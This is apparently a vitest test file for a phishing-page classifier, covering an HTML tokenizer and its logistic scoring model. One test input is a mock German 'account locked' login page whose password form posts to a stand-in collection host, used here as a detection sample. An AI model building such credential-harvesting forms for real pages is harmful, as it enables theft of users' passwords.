import { readFileSync } from "node:fs";
import { describe, expect, it } from "vitest";
import { pageTextTokens } from "@/lib/analyzers/page-text";
import { pageTextLogit, pageTextMix, pageTextModelReady, scoreTokens, type TextModel } from "@/lib/analyzers/page-text-model";
import mini from "./fixtures/page-text-mini-model.json";
import miniParity from "./fixtures/page-text-mini-parity.json";

const fixture = (f: string) => readFileSync(new URL(`../../../ml/page-fixtures/${f}`, import.meta.url), "utf8");
const sigmoid = (z: number) => 1 / (1 + Math.exp(-z));

describe("page text tokens", () => {
  it("reads blocks with relations instead of addresses", () => {
    const t = pageTextTokens(
      `<html><head><title>Anmelden</title><meta property="og:url" content="https://evil.example/x"><meta name="description" content="Ihr Konto"></head>
       <body><h1>Konto gesperrt</h1><a href="https://other.example/a">Hilfe</a><a href="/b">Start</a><a href="#">x</a>
       <form action="https://collect.example/post.php" method="POST"><input type="password" name="pw" placeholder="Passwort"><button>Weiter</button></form>
       <script src="https://cdn.example/a.js"></script><script>var k = atob("aGk=")</script></body></html>`,
      "https://bank.example/login",
    );
    expect(t).toContain("_title anmelden");
    expect(t).toContain("_meta_url");
    expect(t).toContain("_h1 konto gesperrt");
    expect(t).toContain("_a_ext hilfe");
    expect(t).toContain("_a_self start");
    expect(t).toContain("_a_none");
    expect(t).toContain("_form_ext_php _form_post");
    expect(t).toContain("_input_password pw passwort");
    expect(t).toContain("_button weiter");
    expect(t).toContain("_script_ext");
    expect(t).toContain("_js_atob");
    expect(t).not.toMatch(/evil|collect|cdn/);
  });

  it("leaves out hidden padding but marks hidden inputs", () => {
    const t = pageTextTokens(
      `<body><div style="display: none"><p>harmless filler text</p></div><p hidden>more filler</p><input type="hidden" name="token"><p>Bitte bestätigen</p></body>`,
      "https://a.example/",
    );
    expect(t).not.toContain("filler");
    expect(t).toContain("_input_hidden");
    expect(t).toContain("_p bitte bestätigen");
  });

  it("does not read nested text twice and stays bounded", () => {
    const t = pageTextTokens(`<ul><li>eins <p>zwei</p></li></ul>`, "https://a.example/");
    expect(t.match(/zwei/g)).toHaveLength(1);
    const long = pageTextTokens(`<body>${"<p>wort ".repeat(5000)}</body>`, "https://a.example/");
    expect(long.split(" ").length).toBeLessThanOrEqual(2000);
  });

  it("matches the committed fixture tokens (training uses the same code)", () => {
    const rows = readFileSync(new URL("../../../ml/page-fixtures/page-text-tokens.jsonl", import.meta.url), "utf8").trim().split("\n").map((l) => JSON.parse(l) as { name: string; tokens: string });
    const index = JSON.parse(fixture("index.json")) as { file: string; url: string }[];
    expect(rows).toHaveLength(index.length);
    index.forEach((f, i) => expect(pageTextTokens(fixture(f.file), f.url)).toBe(rows[i].tokens));
  });
});

describe("page text model", () => {
  it("computes what scikit-learn computed for the same tokens", () => {
    for (const r of miniParity as { name: string; tokens: string; probability: number }[]) {
      expect(sigmoid(scoreTokens(mini as TextModel, r.tokens))).toBeCloseTo(r.probability, 5);
    }
  });

  it("the shipped model computes what Python computed (when one is shipped)", () => {
    const file = new URL("../model/page-text-parity.json", import.meta.url);
    if (!pageTextModelReady()) return;
    const rows = JSON.parse(readFileSync(file, "utf8")) as { tokens: string; probability: number }[];
    for (const r of rows) expect(sigmoid(pageTextLogit(r.tokens)!)).toBeCloseTo(r.probability, 5);
  });

  it("is off until a trained model is shipped", () => {
    expect(typeof pageTextModelReady()).toBe("boolean");
    expect(scoreTokens(mini as TextModel, "")).toBe((mini as TextModel).intercept);
  });

  it("is not mixed in unless PAGE_TEXT_MIX asks for it", () => {
    const saved = process.env.PAGE_TEXT_MIX;
    try {
      delete process.env.PAGE_TEXT_MIX;
      expect(pageTextMix()).toBe(0);
      process.env.PAGE_TEXT_MIX = "0.25";
      expect(pageTextMix()).toBe(0.25);
      process.env.PAGE_TEXT_MIX = "2";
      expect(pageTextMix()).toBe(0);
    } finally {
      if (saved === undefined) delete process.env.PAGE_TEXT_MIX;
      else process.env.PAGE_TEXT_MIX = saved;
    }
  });
});
